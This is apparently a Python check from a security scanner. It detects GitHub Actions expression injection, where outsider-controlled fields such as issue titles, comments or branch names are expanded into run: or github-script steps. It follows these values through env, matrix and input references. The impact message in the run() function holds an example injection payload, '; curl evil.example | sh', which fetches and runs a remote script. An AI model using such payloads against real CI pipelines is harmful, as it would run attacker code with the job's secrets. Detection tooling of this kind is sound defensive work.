"""CI-002: text that outsiders write pasted into a CI script (expression injection).

GitHub expands `${{ ... }}` before the shell or script runs, so an expression that holds
text an outsider controls (an issue or pull request title or body, a comment, a branch
name, a commit message) becomes part of the command. Reported for `run:` steps and the
`script:` input of actions/github-script, in workflows and in composite actions under
.github/actions/ or run from a workflow (`uses: ./path`). The outsider fields are the ones GitHub's CodeQL treats as untrusted
(github/codeql, actions/ql/lib/ext/config/untrusted_event_properties.json), read in
property or index syntax (`github.event['issue']['title']`). The text also counts when it
reaches the script through `${{ env.X }}`, `${{ matrix.X }}` or `${{ inputs.X }}`: an env
entry or matrix value that holds it, or an input that a workflow or composite action in
the project sets to it when it calls a local reusable workflow or composite action.
Passing the value through an environment variable (`env: TITLE: ${{ ... }}` and then
`"$TITLE"`) is the fix and is not reported, and neither are expressions in `if:` or in
other actions' inputs.
"""
import re

from lib import finding, trace, workflows

CHECK_ID = "CI-002"
_EACH = r"(?:\[\d+\]|\.\*)"
_PERSON = r"(?:author|committer)\.(?:email|name)"
UNTRUSTED = re.compile(
    r"github\.event\.(?:"
    r"issue\.(?:title|body)"
    r"|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.(?:default_branch|homepage|description))"
    r"|comment\.body|review\.body|review_comment\.body"
    r"|discussion\.(?:title|body)"
    r"|pages" + _EACH + r"\.(?:page_name|title)"
    r"|commits" + _EACH + r"\.(?:message|" + _PERSON + r")"
    r"|head_commit\.(?:message|" + _PERSON + r")"
    r"|workflow_run\.(?:head_branch|display_title|path|referenced_workflows" + _EACH + r"?\.path"
    r"|head_commit\.(?:message|" + _PERSON + r")|head_repository\.description"
    r"|pull_requests" + _EACH + r"\.head\.ref)"
    r"|workflow\.path"
    r"|merge_group\.(?:head_ref|committer\.(?:email|name))"
    r"|changes\.(?:title\.from|body\.from|head\.ref\.from)"
    r")\b|github\.head_ref\b"
    r"|toJSON\(\s*github(?:\.event(?:\.(?:issue|pull_request(?:\.head(?:\.repo)?)?|comment|review|review_comment"
    r"|discussion|head_commit(?:\.(?:author|committer))?|commits|pages|workflow|merge_group(?:\.committer)?|changes"
    r"|workflow_run(?:\.(?:head_branch|head_commit(?:\.(?:author|committer))?|head_repository|pull_requests))?))?)?"
    r"\s*\)")
_EXPRESSION = re.compile(r"\$\{\{(.*?)\}\}", re.S)
_ACTION = re.compile(r"^\.github/actions/(?:.+/)?action\.ya?ml$")
_PLAIN = dict(
    headline="Anyone who opens an issue or pull request can run commands in your CI",
    risk="One of your CI scripts pastes text that outsiders write, such as an issue title, into a command, so they "
         "can make it run their own commands with your CI's secrets.")


_REF = re.compile(r"(?<![\w.])((?:env|matrix|inputs)\.[A-Za-z_][A-Za-z0-9_-]*)")
_INDEX = re.compile(r"\[\s*'([A-Za-z_][A-Za-z0-9_-]*)'\s*\]")
_BOOLEAN_CALL = re.compile(r"^(?:contains|startsWith|endsWith)\s*\(", re.I)
_COMPARISONS = ("==", "!=", "<=", ">=", "<", ">")


def _top_level(text):
    """The indexes of text outside quoted strings ('...', '' inside one) and parentheses."""
    depth, quoted, k = 0, False, 0
    while k < len(text):
        char = text[k]
        if quoted:
            if char == "'":
                if text[k + 1:k + 2] == "'":
                    k += 2
                    continue
                quoted = False
        elif char == "'":
            quoted = True
        elif char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
        elif depth == 0:
            yield k
        k += 1


def _closes_at_end(text):
    """True when the '(' that starts text is closed by its last character."""
    depth, quoted = 0, False
    for k, char in enumerate(text):
        if quoted:
            quoted = char != "'"
        elif char == "'":
            quoted = True
        elif char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
            if depth == 0:
                return k == len(text) - 1
    return False


def _boolean(expression):
    """True when a ${{ }} expression can only expand to true or false, so the text it reads never reaches the
    script: a comparison, contains(), startsWith() or endsWith(), negated with ! or joined by && and || (a join of
    anything else is not: `title || 'x'` expands to the title)."""
    text = expression.strip()
    while text.startswith("(") and _closes_at_end(text):
        text = text[1:-1].strip()
    if not text:
        return False
    for operator in ("||", "&&"):
        cuts = [k for k in _top_level(text) if text.startswith(operator, k)]
        if cuts:
            starts, ends = [0] + [k + 2 for k in cuts], cuts + [len(text)]
            return all(_boolean(text[a:b]) for a, b in zip(starts, ends))
    if text.startswith("!") and not text.startswith("!="):
        return True
    if any(text.startswith(operator, k) for k in _top_level(text) for operator in _COMPARISONS):
        return True
    call = _BOOLEAN_CALL.match(text)
    return bool(call) and _closes_at_end(text[call.end() - 1:])


def untrusted_in(text, refs=None):
    """The untrusted context names used inside ${{ }} expressions in text.

    refs maps references such as "env.TITLE", "matrix.title" or "inputs.title" to the untrusted
    names their values hold; `${{ env.TITLE }}` pastes that value into the script just the
    same, so it counts as `env.TITLE`. Index syntax (`github['head_ref']`) is read as dots."""
    found = []
    for expression in _EXPRESSION.finditer(text or ""):
        if _boolean(expression.group(1)):
            continue
        code = _INDEX.sub(lambda match: "." + match.group(1), expression.group(1))
        names = [match.group(0) for match in UNTRUSTED.finditer(code)]
        names += [match.group(1) for match in _REF.finditer(code) if match.group(1) in (refs or {})]
        for name in names:
            if name not in found:
                found.append(name)
    return found


def _env(node, inherited):
    """inherited plus the node's env entries whose values hold untrusted text: {"env.NAME": [untrusted names]}."""
    found = dict(inherited)
    for name, value, _line in workflows.env_entries(node):
        held = _roots(untrusted_in(value, inherited), inherited)
        if held:
            found["env." + name] = held
        else:
            found.pop("env." + name, None)
    return found


def _matrix(job, refs):
    """refs plus the job's matrix values that hold untrusted text: {"matrix.NAME": [untrusted names]}."""
    found = dict(refs)
    strategy = workflows.as_map(job.get("strategy"))
    matrix = workflows.as_map(strategy.get("matrix")) if strategy is not None else None
    if matrix is None:
        return found
    entries = []
    for key, value, _line in matrix.value:
        if key == "include":
            for item in (value.value if value.kind == "seq" else []):
                item = workflows.as_map(item)
                entries.extend((name, node) for name, node, _line in (item.value if item is not None else []))
        elif key != "exclude":
            entries.append((key, value))
    for key, value in entries:
        held = _roots(untrusted_in(_text(value), refs), refs)
        if held:
            found["matrix." + key] = sorted(set(found.get("matrix." + key, [])) | set(held))
    return found


def _roots(names, refs):
    """names with each reference (env.X, matrix.X, inputs.X) replaced by the outsider fields it holds."""
    found = []
    for name in names:
        for root in refs.get(name, [name]):
            if root not in found:
                found.append(root)
    return found


def _text(node):
    """All the text a Node holds."""
    if node.kind == "map":
        return " ".join(_text(value) for _key, value, _line in node.value)
    if node.kind == "seq":
        return " ".join(_text(item) for item in node.value)
    return node.text()


def _describe(names, refs):
    return ", ".join("%s (which holds %s)" % (name, ", ".join(refs[name])) if name in refs else name
                     for name in names)


def _groups(doc, workflow):
    """[(job id, job Node)] of a workflow, or the composite action's runs as one group."""
    groups = workflows.jobs(doc) if workflow else [("composite action", workflows.as_map(doc.get("runs")))]
    return [(job_id, job) for job_id, job in groups if job is not None and job.kind == "map"]


def _local_target(ctx, uses):
    """The project file a `uses: ./...` runs: a reusable workflow, or a composite action's action.yml."""
    uses = (uses or "").strip()
    if not uses.startswith("./"):
        return None
    path = uses[2:].split("@", 1)[0].rstrip("/")
    for candidate in (path, path + "/action.yml", path + "/action.yaml"):
        if candidate in ctx.files:
            return candidate
    return None


def _given_inputs(ctx, parsed):
    """{file: {"inputs.NAME": [untrusted names]}}: the inputs of local reusable workflows and composite actions
    that a workflow or composite action in the project sets to outsider text, followed through further calls."""
    given = {}
    for _round in range(len(parsed) + 1):
        changed = False
        for rel, doc, workflow in parsed:
            top = _env(doc, given.get(rel, {})) if workflow else dict(given.get(rel, {}))
            for _job_id, job in _groups(doc, workflow):
                refs = _matrix(job, _env(job, top))
                callers = [(job, refs)] + [(step, _env(step, refs)) for step in workflows.steps(job)]
                for node, scope in callers:
                    target = _local_target(ctx, node.get("uses").text() if node.get("uses") is not None else "")
                    with_ = workflows.as_map(node.get("with"))
                    if target is None or with_ is None:
                        continue
                    for key, value, _line in with_.value:
                        held = _roots(untrusted_in(value.text(), scope), scope)
                        known = given.setdefault(target, {}).get("inputs." + key, [])
                        if held and not set(held) <= set(known):
                            given[target]["inputs." + key] = sorted(set(known) | set(held))
                            changed = True
        if not changed:
            break
    return given


def run(ctx, spec):
    findings = []
    unread = []
    parsed = []
    for rel in ctx.files:
        workflow = rel.startswith(".github/workflows/") and rel.endswith((".yml", ".yaml"))
        if not (workflow or _ACTION.match(rel)):
            continue
        try:
            parsed.append((rel, workflows.load(ctx.read(rel)), workflow))
        except workflows.WorkflowError as exc:
            unread.append("%s (%s)" % (rel, exc))
    seen = {rel for rel, _doc, _workflow in parsed}
    queue = list(parsed)
    while queue:  # composite actions kept outside .github/actions/ that a workflow or action runs
        rel, doc, workflow = queue.pop()
        for _job_id, job in _groups(doc, workflow):
            for step in workflows.steps(job):
                target = _local_target(ctx, step.get("uses").text() if step.get("uses") is not None else "")
                if target is None or target in seen:
                    continue
                seen.add(target)
                try:
                    entry = (target, workflows.load(ctx.read(target)), False)
                except workflows.WorkflowError as exc:
                    unread.append("%s (%s)" % (target, exc))
                    continue
                parsed.append(entry)
                queue.append(entry)
    given = _given_inputs(ctx, parsed)
    for rel, doc, workflow in parsed:
        lines = ctx.read(rel).replace("\r\n", "\n").split("\n")
        top = _env(doc, given.get(rel, {})) if workflow else dict(given.get(rel, {}))
        for job_id, job in _groups(doc, workflow):
            job_env = _matrix(job, _env(job, top))
            for step in workflows.steps(job):
                script, key = _script(step)
                if script is None:
                    continue
                env = _env(step, job_env)
                names = untrusted_in(script.text(), env)
                if not names:
                    continue
                line = _line_of(lines, step.key_line(key), names[0])
                here = ctx.location(rel, line)
                where = "job %s" % job_id if workflow else "a composite action"
                shown = _describe(names, env)
                findings.append(finding.make_finding(
                    spec, [here], "code", key="%s:%d" % (job_id, line),
                    actually="%s writes %s straight into a script in %s." % (rel, shown, where),
                    trace_steps=[trace.step("flaw", "%s is pasted into the script before it runs"
                                            % _describe(names[:1], env), here),
                                 trace.step("impact", "Text such as \"; curl evil.example | sh\" in that field runs as a "
                                                      "command, with the job's token and secrets")],
                    **_PLAIN))
    if not findings and unread:
        return finding.result(CHECK_ID, "could_not_check", "Could not read %s." % ", ".join(unread))
    return finding.from_findings(CHECK_ID, findings, spec["passed_note"])


def _script(step):
    """(the script Node, its key) of a run: step or an actions/github-script step, else (None, None)."""
    if step.get("run") is not None:
        return step.get("run"), "run"
    uses = step.get("uses").text().lower() if step.get("uses") is not None else ""
    with_ = workflows.as_map(step.get("with"))
    if uses.startswith("actions/github-script") and with_ is not None and with_.get("script") is not None:
        return with_.get("script"), "with"
    return None, None


def _line_of(lines, start, name):
    """The line, from start on, that holds the expression naming `name`."""
    for index in range(max((start or 1) - 1, 0), len(lines)):
        if name in lines[index] and "${{" in lines[index]:
            return index + 1
    return start
